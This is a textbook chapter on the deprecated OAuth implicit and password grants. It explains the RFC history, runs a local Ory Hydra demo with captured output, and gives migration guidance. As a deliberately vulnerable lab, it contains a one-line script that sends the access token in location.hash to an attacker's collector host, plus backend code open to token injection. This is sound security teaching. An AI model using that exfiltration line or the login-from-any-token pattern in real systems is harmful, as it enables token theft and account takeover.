#iam-ory #protocols #hydra

# Legacy grants: implicit and password

> [!abstract] What you will learn
> - What the implicit grant and the resource owner password credentials (ROPC, "password") grant are, why RFC 6749 included them in 2012, and why they made sense at the time.
> - The concrete ways the implicit grant leaks or misuses tokens: browser history, third-party scripts, redirect manipulation with fragment reattachment, and token injection, three of them captured in Chrome against Ory Hydra.
> - Why the password grant is forbidden: the client sees the password, users learn to type it anywhere, and multi-factor and phishing-resistant login become impossible.
> - What the current documents say: RFC 9700 deprecates both, RFC 10017 forbids them for browser apps, and the OAuth 2.1 draft omits them.
> - What Ory Hydra v26.2.0 does: implicit available but off unless a client opts in, password grant not available in the open-source build.
> - What replaced each grant, and how to migrate a client that still uses one.

## The problem

In 2012 a JavaScript application in the browser could not easily call another origin's token endpoint: cross-origin resource sharing (CORS) was not yet widespread, and there was no clean way to keep an authorization code out of the address bar. Many mobile and desktop clients were also being moved from "send the username and password with every request" to OAuth, and needed a migration path. RFC 6749 answered both needs with two extra grants:

- The **implicit grant** (§4.2) returns the access token directly in the redirect, in the URL fragment, so browser JavaScript can pick it up without a token endpoint call. "The implicit grant type is used to obtain access tokens (it does not support the issuance of refresh tokens) and is optimized for public clients known to operate a particular redirection URI" ([RFC 6749 §4.2](https://www.rfc-editor.org/rfc/rfc6749#section-4.2)).
- The **resource owner password credentials grant** (§4.3) lets a client collect the user's username and password and trade them for tokens. RFC 6749 already called it suitable only "where the resource owner has a trust relationship with the client, such as the device operating system or a highly privileged application", and said servers should "only allow it when other flows are not viable" ([RFC 6749 §4.3](https://www.rfc-editor.org/rfc/rfc6749#section-4.3)).

Both decisions aged badly. The browser constraints that justified implicit disappeared, and the attacks on it turned out to have no fix inside the grant. The password grant kept "the password anti-pattern this protocol seeks to avoid" ([RFC 6749 §10.7](https://www.rfc-editor.org/rfc/rfc6749#section-10.7)) and blocks every modern login method. This chapter shows why, so that when you meet these grants in an existing system, you know exactly what is at risk and what to move to.

## The implicit grant

### The messages

```mermaid
sequenceDiagram
    autonumber
    participant B as "Asha's browser (SPA)"
    participant AS as "auth.example.com"
    participant SPA as "app.example.com server"
    B->>AS: GET /oauth2/auth?response_type=token&client_id=spa&redirect_uri=...&state=...
    Note over B,AS: Login and consent as usual
    AS-->>B: 303 Location: https://app.example.com/callback#access_token=...&expires_in=3600&state=...
    B->>SPA: GET /callback (the fragment is not sent)
    SPA-->>B: HTML and JavaScript
    Note over B: Script reads location.hash and uses the token
```

There is no token endpoint and no client authentication; RFC 6749 says the grant "relies on the presence of the resource owner and the registration of the redirection URI. Because the access token is encoded into the redirection URI, it may be exposed to the resource owner and other applications residing on the same device" ([RFC 6749 §4.2](https://www.rfc-editor.org/rfc/rfc6749#section-4.2)).

The fragment was chosen because browsers do not send it to the server, so the token never appears in the client server's access log. That protection is real but narrow: the token is still in the address bar, in the page's JavaScript environment, and in the browser's history.

### What goes wrong

**The token is in the URL.** Browser history keeps it, and history syncs: RFC 10017 notes that "many browsers now also sync browser history to cloud services and to multiple devices, providing an even wider attack surface" ([RFC 10017 §7.2.3.2](https://www.rfc-editor.org/rfc/rfc10017#section-7.2.3.2)). RFC 9700 §4.3.2 describes the same leak for both implicit redirects and tokens passed in query strings.

**Every script on the page can read it.** "When an access token is returned in the fragment, it is visible to any third-party scripts on the page" ([RFC 10017 §7.2.3.4](https://www.rfc-editor.org/rfc/rfc10017#section-7.2.3.4)): analytics, crash reporting, a chat widget. And because the location is standard, a generic injected script can "always look at the `window.location` variable to find an access token" (§7.2.3.3).

**Redirect manipulation wins outright.** If an attacker can make the authorization server send the response to a URI she controls, she gets the token directly, without needing a code exchange. RFC 9700 adds a subtle variant: browsers reattach the original fragment when a redirect's `Location` has none, so a client with an open redirector on its callback path, combined with loose redirect URI matching, forwards the token to the attacker's page (RFC 9700 §4.1.2, which cites RFC 9110 §17.11). Exact redirect URI matching stops this; [[12 - OAuth Attacks and the Security BCP]] covers it.

**Token injection.** OAuth gives a client no way to tell which client an access token was issued to. RFC 6749 itself warned: "For public clients using implicit flows, this specification does not provide any method for the client to determine what client an access token was issued to", and an attacker can "attempt to impersonate the resource owner by providing the access token to a legitimate public client" ([RFC 6749 §10.16](https://www.rfc-editor.org/rfc/rfc6749#section-10.16)). If Asha once used Mallory's app, Mallory holds a token for Asha's account, and any client that treats "I received a valid token" as "this user logged in" will log Mallory in as Asha. RFC 9700 §4.6.1 is blunt: "There is no way to detect such an injection attack in pure-OAuth flows since the token is issued without any binding to the transaction or the particular user agent."

**No refresh, no binding.** The implicit grant issues no refresh token, so clients used long-lived access tokens or silent re-authentication in hidden iframes, which fails wherever third-party cookies are blocked ([[09 - Third-Party Cookies and Browser Privacy Changes]]). And "no standardized method for sender-constraining exists to bind access tokens to a specific client … when the access tokens are issued in the authorization response" ([RFC 9700 §2.1.2](https://www.rfc-editor.org/rfc/rfc9700#section-2.1.2)).

## Seeing it: implicit grant in Chrome against Hydra

The demo in `demos/03-protocols/02-11-legacy-grants/` runs Ory Hydra v26.2.0 with two public implicit clients, `spa` (callback on `127.0.0.1:20343`) and Mallory's `quiz-app` (callback on `127.0.0.1:20344`), plus the auto-approving login UI from [[07 - Device Authorization Flow]]. `spa/main.go` (Go standard library) serves two origins:

- `127.0.0.1:20343` is the single-page app. Its `/callback` page loads a third-party analytics script, reads `location.hash`, and sends the access token to its own backend at `POST /session`, which logs the user in by calling Hydra's `/userinfo` with that token. The backend logs every request it receives.
- `127.0.0.1:20344` is the "analytics provider", which is also Mallory's site. Its script does one thing:

```javascript
new Image().src = "http://127.0.0.1:20344/collect?h=" + encodeURIComponent(location.hash);
```

The `spa` backend's login, the mistake RFC 6749 §10.16 describes:

```go
	req, _ := http.NewRequest("GET", hydraPublic+"/userinfo", nil)
	req.Header.Set("Authorization", "Bearer "+in.AccessToken)
	...
	spaLog.Printf("POST /session -> logged in as %s (from userinfo)", u.Sub)
```

With `-strict`, the backend first introspects the token and refuses it unless `client_id` is `spa`.

> [!warning] Toy code
> Deliberately vulnerable: the implicit grant, a third-party script on the callback page, and a backend that turns any access token into a login. Everything runs on `127.0.0.1` against local servers only.

`run.sh` registers the clients, runs the implicit flow once with curl and once in headless Chrome (fresh profile in a temporary folder the script creates next to itself), reads Chrome's history database with Python's `sqlite3`, performs the injection, and finally tries the password grant. Output (Ory Hydra v26.2.0, Google Chrome 148.0.7778.178, Go 1.27.4, Python 3.13, captured 2026-11-29; two consecutive runs produced identical output apart from token values and one `expires_in` of 3599 versus 3600):

```text
Version:    v26.2.0
Google Chrome 148.0.7778.178 
== 1. Discovery
{"response_types_supported":["code","code id_token","id_token","token id_token","token","token id_token code"],"grant_types_supported":["authorization_code","implicit","client_credentials","refresh_token","urn:ietf:params:oauth:grant-type:device_code"]}
== 2. Implicit grant with curl: the last redirect Hydra sends
HTTP 303 Location: http://127.0.0.1:20343/callback#access_token=ory_at_zglOT...&expires_in=3599&scope=openid+offline_access+reports%3Aread&state=state-0123456789&token_type=bearer
== 3. The same flow in Chrome; the callback page reports what its script sees
page script sees location.hash with: access_token, expires_in, scope, state, token_type
refresh_token present: false
POST /session -> {"logged_in_as":"asha"}
-- server logs during the Chrome run:
[spa]   GET /callback (this is everything the server receives)
[third] GET /pixel.gif Referer: "http://127.0.0.1:20343/"
[third] GET /collect: third-party script sent access_token=ory_at_EAlo2...
[spa]   POST /session -> logged in as asha (from userinfo)
== 4. Chrome's history database after the run
http://127.0.0.1:20343/callback#access_token=ory_at_EAlo2...&expires_in=3600&scope=openid+offline_access+reports%3Aread&state=state-0123456789&token_type=bearer
== 5. Token injection: Asha uses Mallory's quiz-app; Mallory hands that token to spa's backend
quiz-app received: ory_at_RpmbgTGwAg9pm... (client_id: quiz-app)
POST http://127.0.0.1:20343/session -> {"logged_in_as":"asha"}
spa restarted with the client_id check:
POST http://127.0.0.1:20343/session -> {"error":"token not issued to this client"}
== 6. The password grant
{"client_id":"legacy-cli","grant_types":["password"]}
{"error":"invalid_request"}

== spa log (step 5)
[spa]   POST /session -> logged in as asha (from userinfo)
[spa]   POST /session refused: token was issued to "quiz-app", not to spa
```

(Steps 2 and 3 are separate flows, so their tokens differ.)

### Reading the output

- **Step 1:** Hydra advertises `token` and several hybrid response types, and `implicit` among the grant types.
- **Step 2:** the access token arrives in a `303` redirect, in the fragment, together with `expires_in`, `scope` and `state`. No refresh token, although the client asked for `offline_access`: RFC 6749 §4.2 does not allow one.
- **Step 3, three leaks at once:** the `spa` server's log shows that it received only `GET /callback`, so the fragment really did stay in the browser. But the page's own script saw the token (expected), the third-party script sent the full token to `127.0.0.1:20344/collect` (RFC 10017 §7.2.3.4), and the image request's `Referer` was only the origin, because Chrome's default referrer policy and the Fetch standard strip fragments. The fragment did not leak through `Referer`; it leaked through JavaScript.
- **Step 4:** Chrome's `History` database holds the complete callback URL, token included. Anyone who can read that profile, or anything it syncs to, has the token for its lifetime.
- **Step 5:** the token issued to Mallory's `quiz-app` logged Mallory into `spa` as Asha. The `spa` backend asked Hydra "whose token is this?" (`/userinfo`) but not "was it issued to me?". With the `client_id` check the injection fails, which is the "additional security mechanism" RFC 6749 §10.16 demands for anyone using the authorization process as login.
- **Step 6:** Hydra accepted the registration of a client with `grant_types: ["password"]`, then refused the grant with a bare `invalid_request`. The open-source build has no handler for it.

## The password grant

Illustrative request (RFC 6749 §4.3.2), the kind a legacy client sends:

```http
POST /oauth2/token HTTP/1.1
Host: auth.example.com
Authorization: Basic bGVnYWN5LWNsaTouLi4=
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=asha&password=correct-horse-battery-staple&scope=reports%3Aread
```

That single request is the whole flow, and every problem is visible in it:

- **The client sees the password.** RFC 6749 §10.7: "The client could abuse the password, or the password could unintentionally be disclosed to an attacker (e.g., via log files or other records kept by the client)". It also notes the client "can obtain access tokens with a broader scope than desired by the resource owner", because the user is not involved after handing over the password.
- **Users learn to type passwords into apps.** RFC 9700 §2.4 names "training users to enter their credentials in places other than the authorization server", which is exactly the habit phishing exploits.
- **No modern login.** "[T]he resource owner password credentials grant is not designed to work with two-factor authentication and authentication processes that require multiple user interaction steps", and WebAuthn "may be impossible to implement with this grant type, as it is usually bound to a specific web origin" ([RFC 9700 §2.4](https://www.rfc-editor.org/rfc/rfc9700#section-2.4)). Passkeys ([[07 - Passkeys and WebAuthn]]), TOTP, single sign-on and federation to another IdP all need the user to be at the authorization server.

RFC 9700's verdict is one sentence: "The resource owner password credentials grant [RFC6749] MUST NOT be used." RFC 10017 repeats it for browser applications and explains what the redirect gives you instead: "the opportunity to prompt the user for secure non-phishable authentication options, take advantage of single sign-on sessions, or use third-party identity providers" ([RFC 10017 §7.3](https://www.rfc-editor.org/rfc/rfc10017#section-7.3)).

## Where the standards stand now

| Document | Implicit grant | Password grant |
|---|---|---|
| RFC 6749 (October 2012) | Defined (§4.2), with warnings (§10.3, §10.16) | Defined (§4.3), "SHOULD minimize use" (§10.7) |
| RFC 9700, OAuth 2.0 Security Best Current Practice (January 2025) | Clients "SHOULD NOT use the implicit grant (response type token) or other response types issuing access tokens in the authorization response" unless injection and leakage are prevented (§2.1.2) | "MUST NOT be used" (§2.4) |
| RFC 10017, OAuth 2.0 for Browser-Based Applications (BCP 212, August 2026) | Authorization servers "MUST NOT issue access tokens in the authorization response"; browser clients "MUST use the Authorization Code grant type and MUST NOT use the Implicit grant type" (§7.2) | "MUST NOT be used" (§7.3) |
| OAuth 2.1 draft (`draft-ietf-oauth-v2-1-17`, October 2026, not yet an RFC) | "omitted from this specification as per Section 2.1.2 of [RFC9700]"; `response_type=token` "is no longer defined" (§10, §10.1) | "omitted from this specification as per Section 2.4 of [RFC9700]" (§10) |

> [!info] Standard versus implementation
> RFC 10017 was published while this book was being written; earlier chapters cite its last draft (`draft-ietf-oauth-browser-based-apps-27`). The OAuth 2.1 document is still an Internet-Draft; its status is tracked in [[01 - OAuth 2.1 and the Consolidated Rules]].

Note what the deprecation does *not* cover: `response_type=id_token` (an OpenID Connect ID token in the front channel, with no access token) is outside the removal (OAuth 2.1 draft §10.1), and the hybrid `code id_token` response type still returns the access token from the token endpoint.

## What replaced them

| Legacy use | Replacement |
|---|---|
| Single-page app getting tokens with implicit | Authorization code with PKCE ([[03 - Authorization Code Flow with PKCE]]); better, a backend for frontend that keeps tokens server-side ([[10 - Tokens vs Sessions]]). RFC 10017 §7.2.1 explains why the old reasons are gone: the Session History API removes the code from the URL without a reload, and CORS at the token endpoint lets the app call it cross-origin |
| "Login with OAuth" by reading the access token | OpenID Connect: an ID token whose `aud` is your client ID ([[01 - What OIDC Adds to OAuth]]) |
| First-party mobile or desktop app collecting passwords | Authorization code with PKCE through the system browser ([[07 - OAuth for Native Apps and CLIs]]) |
| CLI or TV collecting passwords | Device authorization grant ([[07 - Device Authorization Flow]]) or loopback redirect |
| Server-to-server with a "service user" password | Client credentials ([[06 - Client Credentials]]) |
| Migrating legacy Basic-auth clients | A time-boxed bridge on the old system, not on the new authorization server; or API keys designed as such ([[15 - API Keys and Service Credentials]]) |

## How it looks in Ory

**Implicit in Hydra v26.2.0.** The handlers are always loaded: `compose.OAuth2AuthorizeImplicitFactory` and `compose.OpenIDConnectImplicitFactory` are in `defaultFactories` in `fositex/config.go`, and discovery advertises `token` and `implicit` (step 1). There is no global switch to remove them. What protects you is the client registration: a client without explicit `grant_types` gets `["authorization_code"]` and without `response_types` gets `["code"]` (`client/client.go`, `GetGrantTypes` and `GetResponseTypes`), so implicit works only for clients registered with `"grant_types": ["implicit"]` and `"response_types": ["token"]`.

> [!danger] Production-critical
> Audit your Hydra clients for `implicit` in `grant_types` and `token` in `response_types` (`hydra list clients`, or `GET /admin/clients`). Remove them and migrate those clients to the code flow with PKCE. Also set `oauth2.pkce.enforced_for_public_clients: true`, which [[12 - OAuth Attacks and the Security BCP]] demonstrates.

**Password grant in Hydra v26.2.0.** Not available. fosite contains a password grant handler (`compose.OAuth2ResourceOwnerPasswordCredentialsFactory` in `fosite/compose/compose_oauth2.go`), but Hydra's open-source `defaultFactories` does not load it; the registry has an `ExtraFositeFactories` hook through which other builds can add handlers. Ory's documentation describes the password grant as supported "only in special cases as we prepare for OAuth 2.1" and documents a version that checks credentials against Ory Identities ([OAuth2 concepts](https://www.ory.sh/docs/oauth2-oidc/overview/oauth2-concepts) and [Resource owner password flow](https://www.ory.sh/docs/oauth2-oidc/resource-owner-password-grant), read 2026-11-29); in this book's terms that is an Ory Network or Enterprise License feature, not part of the open-source v26.2.0 release. Two details from step 6 matter when you debug a legacy client: Hydra lets you register `password` as a grant type, and it answers the request with `invalid_request` rather than `unsupported_grant_type`.

> [!question] Verify against current documentation
> Which Ory editions offer the password grant, and under what conditions, is commercial packaging that can change. Check [[03 - Ory Network vs Self-Hosted vs Enterprise License]] and the current Ory documentation before planning a migration around it.

**Kratos's native-app API flows are not the password grant.** Kratos lets native apps submit login forms through its API (`/self-service/login/api`), which looks similar from a distance: the app collects the password. The differences are that Kratos is the identity system itself (no third-party client sees the password), the flow supports second factors, and it issues a Kratos session, not OAuth tokens to an arbitrary client ([[04 - Registration and Login]]). Do not use it to hand passwords to apps you do not control.

## Failure modes

| Symptom | Likely cause |
|---|---|
| Access tokens found in browser history, analytics events or error reports | Implicit grant, or tokens in query strings |
| User of app A ends up logged in to app B as someone else | App B uses access tokens for login without checking the client they were issued to (token injection) |
| SPA users are logged out every hour, or silent renew stops working | Implicit has no refresh token; hidden-iframe renewal fails where third-party cookies are blocked |
| Users cannot use passkeys or MFA in one app | That app uses the password grant |
| `invalid_request` from Hydra for `grant_type=password` | Open-source Hydra has no password grant handler |
| Legacy SPA breaks after tightening Hydra clients | It still used `response_type=token`; migrate to code with PKCE |

## Debugging

- **Find implicit clients:** `curl -s http://hydra-admin:4445/admin/clients | jq -r '.[] | select(.response_types | index("token")) | .client_id'`.
- **Find implicit traffic:** authorization requests with `response_type=token` in your gateway or Hydra access logs, and `#access_token=` in front-end error reports (which is itself the leak).
- **Check what a token was issued to:** introspection's `client_id` ([[09 - Introspection and Revocation]]). If a client cannot answer "was this token issued to me?", it must not use tokens as proof of login.
- **Inspect your own browser:** search history for `access_token=`; any hit is a token that leaked into a synced, long-lived store.

## When to use these grants

| Situation | Choice |
|---|---|
| New browser app | Never implicit. Code with PKCE, preferably behind a BFF |
| New native app, CLI or device | Never the password grant. System browser with PKCE, loopback, or device grant |
| Existing implicit client | Migrate to code with PKCE; until then, short token lifetimes, no third-party scripts on the callback page, `history.replaceState` to strip the fragment immediately, and exact redirect URIs |
| Existing password-grant client | Migrate; until then, restrict scopes and lifetime, and never allow it for accounts with MFA or admin rights |
| Automated tests that "need" the password grant | Use client credentials for machine identities, or drive the real login with a test browser |

## Key takeaways

- The implicit grant puts the access token in the URL fragment; that keeps it out of server logs but puts it in browser history, in reach of every script on the page, and in the hands of anyone who can redirect the response.
- OAuth alone cannot tell a client which client a token was issued to; using access tokens as proof of login invites token injection.
- The password grant hands the user's password to the client and rules out MFA, passkeys and federation.
- RFC 9700 deprecates implicit and forbids the password grant; RFC 10017 forbids both for browser apps; the OAuth 2.1 draft omits both.
- Hydra v26.2.0 supports implicit only for clients registered for it, and does not ship the password grant in the open-source build.
- Replacements: authorization code with PKCE (ideally with a BFF), OpenID Connect for login, device grant or loopback for CLIs, client credentials for machines.

## Common misconceptions

- **"The fragment is never sent anywhere, so the token is safe."** It is not sent to the server, but it is in history, in the page's JavaScript, and in every third-party script on that page.
- **"Implicit is fine if the token is short-lived."** Short lifetimes reduce damage; they do not stop theft or injection. RFC 10017 §7.2.3.2 says this explicitly for history.
- **"The password grant is safe for our own first-party apps."** It still rules out MFA and passkeys, still trains users to type passwords into apps, and still puts passwords in app memory and logs.
- **"If the userinfo call succeeds, the user logged in to my app."** It proves the token is valid for that user, not that it was issued to your app.
- **"OAuth 2.1 already removed these grants."** OAuth 2.1 is still a draft. RFC 9700 and RFC 10017, both published, are what deprecate and forbid them today.

## Self-check questions

1. Why did RFC 6749 put the implicit grant's token in the fragment rather than the query string, and what did that protect against?
2. In step 3, list the places the access token was visible, and the one place it was not.
3. Explain the token injection in step 5 and the check that stopped it.
4. Name three things the password grant makes impossible or unsafe, with the RFC that says so.
5. What does Hydra v26.2.0 do with a client registered with `grant_types: ["password"]`?
6. A team says their SPA must keep using implicit because "the token endpoint is on another domain". What do you answer?

> [!success]- Answers
> 1. Browsers do not send the fragment to the server, so the token stays out of the client server's access logs and out of the request line. It does not protect against history, page scripts, third-party scripts, or redirect manipulation.
> 2. Visible: in the redirect `Location` header, in the page's own JavaScript, in the third-party analytics script (which sent it to its own server), and in Chrome's history database. Not visible: the `spa` server's request log (only `GET /callback`) and the `Referer` sent to the third party (origin only).
> 3. Asha had authorized Mallory's `quiz-app`, so Mallory held a valid access token for Asha. She sent it to `spa`'s backend, which used `/userinfo` to find the user and created a session for Asha. Checking that the token's `client_id` (from introspection) is `spa` rejected it. RFC 6749 §10.16 requires such a mechanism for any client that uses OAuth as login; OpenID Connect's ID token with `aud` is the standard one.
> 4. Any three of: the client sees and can leak or abuse the password (RFC 6749 §10.7); users are trained to type credentials outside the authorization server (RFC 9700 §2.4); two-factor and multi-step authentication do not fit (RFC 9700 §2.4); WebAuthn is impractical (RFC 9700 §2.4); single sign-on and third-party identity providers are unavailable (RFC 10017 §7.3); the client can request broader scope than the user intended (RFC 6749 §10.7).
> 5. It stores the client, but the token endpoint answers `grant_type=password` with `invalid_request`, because the open-source build loads no password grant handler.
> 6. That was the 2012 reason; RFC 10017 §7.2.1 explains that CORS support at the token endpoint now lets the app call it cross-origin, and the Session History API removes the code from the URL without a reload. Use the authorization code flow with PKCE, ideally behind a BFF.

## Exercises

1. Add `history.replaceState(null, "", location.pathname)` as the first line of the callback page's script, rerun, and check Chrome's history database again. What does this fix, and what does it not fix?
2. Migrate `spa` to the authorization code flow with PKCE: change the client registration, the authorization request, and the callback. Which of the four leaks from step 3 and step 5 disappear?
3. Replace the `client_id` introspection check with OpenID Connect: request `response_type=code` with `openid`, and log the user in only from an ID token whose `aud` is `spa` and whose `nonce` matches. Read [[02 - ID Tokens and Their Validation]] first.
4. Write a script that lists every Hydra client using `implicit` or `token`, and the number of authorization requests each made in the last day according to your logs.
5. For a hypothetical legacy CLI that uses the password grant against another provider, write the migration plan to the device grant: client registration changes, user communication, and the date the old grant is turned off.

## What changed in your mental model?

Before: the implicit and password grants are older, simpler alternatives you can still pick when convenient. After: both were compromises for 2012 constraints that no longer exist, and both have attacks with no fix inside the grant: tokens in URLs and in reach of every script, tokens that cannot be tied to the client, and passwords handed to clients that should never see them. You now treat either grant in a system as a migration item with a risk you can name precisely.

## Can you explain this to a teammate?

A teammate maintains an internal dashboard that uses the implicit grant and a popular analytics script, and says "it's internal, the token only lasts an hour". In two minutes, using steps 3 and 4 of the demo, explain where that token ends up and what the migration to code with PKCE changes.

## Red-team this design

> A partner portal is a single-page app that uses the implicit grant with 8-hour access tokens and loads a marketing tag manager on every page. It logs users in by sending the access token to its backend, which calls `/userinfo`. Its redirect URIs are registered as `https://portal.example.com/*` because marketing adds landing pages often, and `/go?to=` on the portal redirects anywhere. The portal's mobile app uses the password grant "for a native login experience", and support staff use the same app with admin accounts.

What can go wrong?

> [!success]- Discussion
> - **Implicit plus a tag manager:** every tag the marketing team adds can read the access token from `location.hash` (RFC 10017 §7.2.3.4).
> - **8-hour tokens in history:** a day's worth of access in every synced browser history (RFC 10017 §7.2.3.2).
> - **Login from `/userinfo`:** token injection; a token from any other client of the same authorization server logs the attacker in as its owner (RFC 6749 §10.16).
> - **Wildcard redirect URI plus an open redirector:** the authorization response can be routed through `/go?to=` to an attacker page, with the fragment reattached by the browser (RFC 9700 §4.1.2).
> - **Password grant in the mobile app:** the app sees passwords, admin accounts cannot use MFA or passkeys, and users learn to type portal passwords into apps (RFC 9700 §2.4).
> - **Better design:** code with PKCE through a BFF, OpenID Connect ID token validation for login, exact redirect URIs, no open redirector, no third-party tags on authenticated pages, short access tokens with refresh rotation, system-browser login with PKCE for the mobile app, and MFA for admin accounts.

## Common interview and system-design question

*"Why is the implicit flow deprecated, and what should a single-page app use?"* A strong answer explains that implicit returns the access token in the URL fragment, where browser history, page and third-party scripts and redirect manipulation can reach it, that it cannot issue refresh tokens or sender-constrained tokens, and that OAuth gives the client no way to detect an injected token. It cites RFC 9700 §2.1.2 and RFC 10017 §7.2, notes that the original reasons (no CORS, no way to clean the URL) are gone, and recommends the authorization code flow with PKCE, preferably behind a backend for frontend, with OpenID Connect for login. Strong candidates add that the password grant is forbidden (RFC 9700 §2.4) because it exposes passwords and blocks MFA and passkeys.

## What to build next

Do exercise 2: migrating the demo's SPA from implicit to code with PKCE, and rerunning the same Chrome checks, shows exactly which leaks each change closes. Then read [[12 - OAuth Attacks and the Security BCP]], which collects these attacks and the rest of RFC 9700 in one place.

**Next:** [[12 - OAuth Attacks and the Security BCP]]
